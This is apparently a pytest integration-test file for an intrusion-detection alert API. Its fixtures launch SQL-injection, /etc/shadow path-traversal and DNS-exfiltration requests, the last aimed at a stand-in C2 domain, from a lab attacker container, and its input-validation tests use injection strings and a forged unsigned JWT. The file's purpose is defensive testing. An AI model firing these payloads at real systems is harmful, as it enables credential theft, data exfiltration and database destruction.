"""v0.8 API integration tests: TC-28 .. TC-38 against the containerised API (port 18000)."""
import statistics
import time
import uuid

import httpx
import pytest

import lab

API = lab.API_URL
ATT, TGT = lab.ATTACKER_IP, lab.TARGET_IP


@pytest.fixture(scope="module")
def seeded(lab_ch):
    """Generate a known set of attacks and wait until the alerts are stored."""
    lab.exec_in("attacker",
                f"curl -s -o /dev/null 'http://{TGT}/item?id=1%20UNION%20SELECT%20a,b%20FROM%20c--'; "
                f"curl -s -o /dev/null --path-as-is 'http://{TGT}/get?f=../../../../etc/shadow'; "
                f"dig @{TGT} +tries=1 +timeout=1 "
                "nbswy3dpeb3w64tmmqqgc3tef5xxe2lopbqws3tmmvzgk3tufzxa.7.exfil-c2.example.net A")
    deadline = time.time() + 60
    while time.time() < deadline:
        n = lab_ch.scalar("SELECT uniqExact(sid) FROM nids.alerts WHERE sid IN (1000003,1000005,1000006)")
        if int(n or 0) == 3:
            break
        time.sleep(1)
    else:
        pytest.fail("seed alerts did not arrive")
    return lab_ch


@pytest.fixture(scope="module")
def http():
    with httpx.Client(base_url=API, timeout=10) as c:
        yield c


def login(http, user, pw):
    return http.post("/api/v1/auth/login", json={"username": user, "password": pw})


@pytest.fixture(scope="module")
def admin(http, seeded):
    r = login(http, lab.ADMIN_USER, lab.ADMIN_PASSWORD)
    assert r.status_code == 200, r.text
    return {"Authorization": f"Bearer {r.json()['access_token']}"}


# TC-28 --------------------------------------------------------------------------------
def test_tc28_health_is_public_and_reports_dependencies(http, seeded):
    r = http.get("/health")
    assert r.status_code == 200
    body = r.json()
    assert body == {"status": "ok", "version": lab_version(), "clickhouse": True, "postgres": True}


def lab_version():
    return (lab.ROOT / "VERSION").read_text().strip()


# TC-29 --------------------------------------------------------------------------------
def test_tc29_login_success_and_failures(http, admin):
    r = login(http, lab.ADMIN_USER, lab.ADMIN_PASSWORD)
    body = r.json()
    assert body["token_type"] == "bearer" and body["role"] == "admin" and body["expires_in"] == 3600
    bad_pw = login(http, lab.ADMIN_USER, "wrong-password-123")
    no_user = login(http, "ghost-" + uuid.uuid4().hex[:6], "wrong-password-123")
    assert bad_pw.status_code == no_user.status_code == 401
    assert bad_pw.json() == no_user.json(), "must not reveal whether the user exists"
    me = http.get("/api/v1/auth/me", headers=admin).json()
    assert (me["username"], me["role"]) == ("admin", "admin")
    assert "users:manage" in me["permissions"]          # v1.4: /auth/me also lists the caller's permissions


# TC-30 --------------------------------------------------------------------------------
@pytest.mark.parametrize("path", ["/api/v1/alerts", "/api/v1/stats/summary", "/api/v1/zeek",
                                  "/api/v1/auth/me", "/api/v1/users"])
@pytest.mark.parametrize("auth", [None, "Bearer not-a-jwt", "Basic YWRtaW46YWRtaW4=",
                                  "Bearer eyJhbGciOiJub25lIn0.eyJzdWIiOiJhZG1pbiJ9."])
def test_tc30_protected_endpoints_require_valid_token(http, seeded, path, auth):
    headers = {"Authorization": auth} if auth else {}
    assert http.get(path, headers=headers).status_code == 401


# TC-31 --------------------------------------------------------------------------------
def test_tc31_alert_list_and_pagination(http, admin):
    full = http.get("/api/v1/alerts", params={"limit": 500}, headers=admin).json()
    assert full["total"] >= 3 and len(full["items"]) == min(full["total"], 500)
    ids = [a["id"] for a in full["items"]]
    assert len(set(ids)) == len(ids)
    ts = [a["ts"] for a in full["items"]]
    assert ts == sorted(ts, reverse=True), "default sort must be newest first"
    snap = full["snapshot"]
    p1 = http.get("/api/v1/alerts", params={"limit": 2, "offset": 0, "snapshot": snap}, headers=admin).json()
    p2 = http.get("/api/v1/alerts", params={"limit": 2, "offset": 2, "snapshot": snap}, headers=admin).json()
    assert p1["total"] == p2["total"] == full["total"]
    assert [a["id"] for a in p1["items"] + p2["items"]] == ids[:4]
    a = full["items"][0]
    for k in ("id", "ts", "sensor_id", "src_ip", "dest_ip", "sid", "signature", "severity", "community_id"):
        assert k in a


def test_tc31_snapshot_hides_alerts_that_arrive_later(http, admin, seeded):
    first = http.get("/api/v1/alerts", params={"limit": 1}, headers=admin).json()
    lab.exec_in("attacker", f"curl -s -o /dev/null --path-as-is 'http://{TGT}/x?p=../../../../etc/hosts'")
    deadline = time.time() + 30
    while time.time() < deadline:
        live = http.get("/api/v1/alerts", params={"limit": 1}, headers=admin).json()
        if live["total"] > first["total"]:
            break
        time.sleep(0.5)
    else:
        pytest.fail("new alert never arrived")
    again = http.get("/api/v1/alerts", params={"limit": 1, "snapshot": first["snapshot"]}, headers=admin).json()
    assert again["total"] == first["total"]
    assert again["items"][0]["id"] == first["items"][0]["id"]


# TC-32 --------------------------------------------------------------------------------
def test_tc32_filters_narrow_results(http, admin):
    get = lambda **p: http.get("/api/v1/alerts", params={"limit": 500, **p}, headers=admin).json()  # noqa
    by_sid = get(sid=1000003)
    assert by_sid["total"] >= 1 and {a["sid"] for a in by_sid["items"]} == {1000003}
    by_src = get(src_ip=ATT)
    assert by_src["total"] >= 3 and {a["src_ip"] for a in by_src["items"]} == {ATT}
    sev = by_sid["items"][0]["severity"]
    assert {a["severity"] for a in get(severity=sev)["items"]} == {sev}
    newest = get()["items"][0]["ts"]
    assert get(start=newest)["total"] >= 1
    assert all(a["ts"] >= newest for a in get(start=newest)["items"])
    assert get(end="2000-01-01T00:00:00Z")["total"] == 0
    assert get(sid=1000003, src_ip="198.51.100.250")["total"] == 0


# TC-33 --------------------------------------------------------------------------------
def test_tc33_search(http, admin):
    r = http.get("/api/v1/alerts", params={"q": "directory traversal"}, headers=admin).json()
    assert r["total"] >= 1 and all("traversal" in a["signature"].lower() for a in r["items"])
    assert http.get("/api/v1/alerts", params={"q": "1000005"}, headers=admin).json()["total"] >= 1
    assert http.get("/api/v1/alerts", params={"q": "no-such-signature-xyz"}, headers=admin).json()["total"] == 0
    z = http.get("/api/v1/zeek", params={"log_type": "http", "q": "UNION"}, headers=admin).json()
    assert z["items"] and z["items"][0]["raw"]["method"] == "GET"


# TC-34 --------------------------------------------------------------------------------
def test_tc34_alert_detail(http, admin):
    item = http.get("/api/v1/alerts", params={"sid": 1000006, "limit": 1}, headers=admin).json()["items"][0]
    d = http.get(f"/api/v1/alerts/{item['id']}", headers=admin)
    assert d.status_code == 200
    d = d.json()
    assert d["id"] == item["id"] and d["raw"]["event_type"] == "alert"
    assert d["raw"]["alert"]["signature_id"] == 1000006
    assert http.get(f"/api/v1/alerts/{uuid.uuid4()}", headers=admin).status_code == 404
    assert http.get("/api/v1/alerts/not-a-uuid", headers=admin).status_code == 422


# TC-35 --------------------------------------------------------------------------------
def test_tc35_stats_consistent_with_list(http, admin):
    s = http.get("/api/v1/stats/summary", headers=admin).json()
    total = http.get("/api/v1/alerts", params={"limit": 1, "snapshot": s["snapshot"]},
                     headers=admin).json()["total"]
    assert s["total"] == total
    assert sum(r["n"] for r in s["by_severity"]) == total
    assert sum(r["n"] for r in s["timeline"]) == total
    assert {1000003, 1000005, 1000006} <= {r["sid"] for r in s["top_signatures"]} or len(s["top_signatures"]) == 10
    assert any(r["src_ip"] == ATT for r in s["top_sources"])
    # stats honour the same filters as the list
    fs = http.get("/api/v1/stats/summary", params={"q": "1000003"}, headers=admin).json()
    fl = http.get("/api/v1/alerts", params={"q": "1000003", "snapshot": fs["snapshot"], "limit": 1},
                  headers=admin).json()
    assert fs["total"] == fl["total"] >= 1 and [r["sid"] for r in fs["top_signatures"]] == [1000003]


# TC-36 --------------------------------------------------------------------------------
@pytest.mark.parametrize("params", [
    {"limit": 501}, {"limit": 0}, {"offset": -1}, {"src_ip": "1.2.3.4' OR '1'='1"},
    {"dest_ip": "not-an-ip"}, {"sort": "ts; DROP TABLE nids.alerts"}, {"severity": 9},
    {"start": "yesterday"}, {"start": "2026-02-01T00:00:00Z", "end": "2026-01-01T00:00:00Z"},
])
def test_tc36_invalid_input_rejected(http, admin, params):
    assert http.get("/api/v1/alerts", params=params, headers=admin).status_code == 422


def test_tc36_injection_strings_are_data_not_sql(http, admin, seeded):
    before = int(seeded.scalar("SELECT count() FROM nids.alerts"))
    for q in ["' OR 1=1 --", "x') OR ('1'='1", "1; DROP TABLE nids.alerts", "\\' OR 1=1 --"]:
        r = http.get("/api/v1/alerts", params={"q": q}, headers=admin)
        assert r.status_code == 200 and r.json()["total"] == 0, (q, r.text)
        r = http.get("/api/v1/alerts", params={"category": q}, headers=admin)
        assert r.status_code == 200 and r.json()["total"] == 0
    assert int(seeded.scalar("SELECT count() FROM nids.alerts")) >= before


# TC-37 --------------------------------------------------------------------------------
def test_tc37_rbac_admin_creates_viewer_viewer_is_read_only(http, admin):
    name = "viewer-" + uuid.uuid4().hex[:6]
    pw = "Viewer-Pass-" + uuid.uuid4().hex[:6]
    r = http.post("/api/v1/users", json={"username": name, "password": pw, "role": "viewer"}, headers=admin)
    assert r.status_code == 201 and "password_hash" not in r.json()
    assert http.post("/api/v1/users", json={"username": name, "password": pw, "role": "viewer"},
                     headers=admin).status_code == 409
    assert http.post("/api/v1/users", json={"username": "weak-" + name[-4:], "password": "short"},
                     headers=admin).status_code == 422
    vt = login(http, name, pw).json()
    assert vt["role"] == "viewer"
    vh = {"Authorization": f"Bearer {vt['access_token']}"}
    assert http.get("/api/v1/alerts", headers=vh).status_code == 200
    assert http.get("/api/v1/users", headers=vh).status_code == 403
    assert http.post("/api/v1/users", json={"username": "x" + name, "password": pw, "role": "admin"},
                     headers=vh).status_code == 403
    pw_col = lab.compose("exec", "-T", "postgres", "psql", "-U", "nids", "-d", "nids", "-tAc",
                         f"SELECT password_hash FROM users WHERE username = '{name}'").stdout.strip()
    assert pw_col.startswith("pbkdf2_sha256$") and pw not in pw_col


# TC-38 --------------------------------------------------------------------------------
def test_tc38_login_lockout_after_5_failures(http, admin):
    name = "locktest-" + uuid.uuid4().hex[:6]
    pw = "Lock-Test-Pass-123"
    assert http.post("/api/v1/users", json={"username": name, "password": pw, "role": "analyst"},
                     headers=admin).status_code == 201
    codes = [login(http, name, "bad-password-000").status_code for _ in range(5)]
    assert codes == [401] * 5
    locked = login(http, name, pw)  # correct password, but locked
    assert locked.status_code == 429 and int(locked.headers["Retry-After"]) > 0
    audit = lab.compose("exec", "-T", "postgres", "psql", "-U", "nids", "-d", "nids", "-tAc",
                        f"SELECT count(*) FROM audit_log WHERE username = '{name}' AND action = 'login_failed'"
                        ).stdout.strip()
    assert audit == "5"


def test_tc38_alert_list_latency_p95_under_500ms(http, admin):
    for _ in range(3):                         # warm-up: connection set-up and first-query compilation
        http.get("/api/v1/alerts", params={"limit": 100}, headers=admin)
    times = []
    for _ in range(20):
        t = time.perf_counter()
        assert http.get("/api/v1/alerts", params={"limit": 100}, headers=admin).status_code == 200
        times.append(time.perf_counter() - t)
    p95 = statistics.quantiles(times, n=20)[18]
    print(f"\nGET /api/v1/alerts p95 = {p95 * 1000:.0f} ms")
    assert p95 < 0.5
